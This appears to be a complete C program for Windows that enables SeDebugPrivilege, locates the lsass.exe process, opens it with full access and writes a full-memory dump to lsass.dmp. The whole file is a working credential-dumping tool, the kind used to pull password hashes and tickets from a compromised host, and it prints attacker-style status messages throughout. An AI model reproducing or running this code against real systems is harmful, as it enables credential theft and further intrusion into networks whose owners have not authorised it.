#include <windows.h>
#include <dbghelp.h>
#include <tlhelp32.h>
#include <stdio.h>

#pragma comment(lib, "Dbghelp.lib")

static BOOL EnableDebugPrivilege(void)
{
    HANDLE hToken;
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken))
        return FALSE;

    if (!LookupPrivilegeValueW(NULL, L"SeDebugPrivilege", &luid))
    {
        CloseHandle(hToken);
        return FALSE;
    }

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    BOOL result = AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);

    DWORD error = GetLastError();
    CloseHandle(hToken);

    if (result && error == ERROR_SUCCESS)
    {
        return TRUE;
    }

    if (error == ERROR_NOT_ALL_ASSIGNED)
    {
        printf("[-] Failed to assign SeDebugPrivilege. Run as administrator.\n");
    }

    return FALSE;
}

int main(void) {
    DWORD lsassPID = 0;
    HANDLE lsassHandle = NULL;

    if (EnableDebugPrivilege()) {
        printf("[+] SeDebugPrivilege enabled\n");
    } else {
        printf("[!] SeDebugPrivilege not enabled, OpenProcess may fail\n");
    }

    HANDLE outFile = CreateFileW(L"lsass.dmp", GENERIC_ALL, 0, NULL,
                                 CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (outFile == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFile failed: %lu\n", GetLastError());
        return 1;
    }

    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) {
        printf("[-] CreateToolhelp32Snapshot failed: %lu\n", GetLastError());
        CloseHandle(outFile);
        return 1;
    }

    PROCESSENTRY32W processEntry;
    ZeroMemory(&processEntry, sizeof(processEntry));
    processEntry.dwSize = sizeof(PROCESSENTRY32W);

    if (Process32FirstW(snapshot, &processEntry)) {
        do {
            if (lstrcmpiW(processEntry.szExeFile, L"lsass.exe") == 0) {
                lsassPID = processEntry.th32ProcessID;
                printf("[+] Got lsass.exe PID: %lu\n", lsassPID);
                break;
            }
        } while (Process32NextW(snapshot, &processEntry));
    }
    CloseHandle(snapshot);

    if (lsassPID == 0) {
        printf("[-] lsass.exe not found\n");
        CloseHandle(outFile);
        return 1;
    }

    lsassHandle = OpenProcess(PROCESS_ALL_ACCESS, 0, lsassPID);
    if (lsassHandle == NULL) {
        printf("[-] OpenProcess failed: %lu\n", GetLastError());
        CloseHandle(outFile);
        return 1;
    }

    BOOL isDumped = MiniDumpWriteDump(lsassHandle, lsassPID, outFile,
                                      MiniDumpWithFullMemory, NULL, NULL, NULL);

    if (isDumped) {
        printf("[+] lsass dumped successfully!\n");
    } else {
        printf("[-] MiniDumpWriteDump failed: %lu\n", GetLastError());
    }

    CloseHandle(lsassHandle);
    CloseHandle(outFile);
    return 0;
}
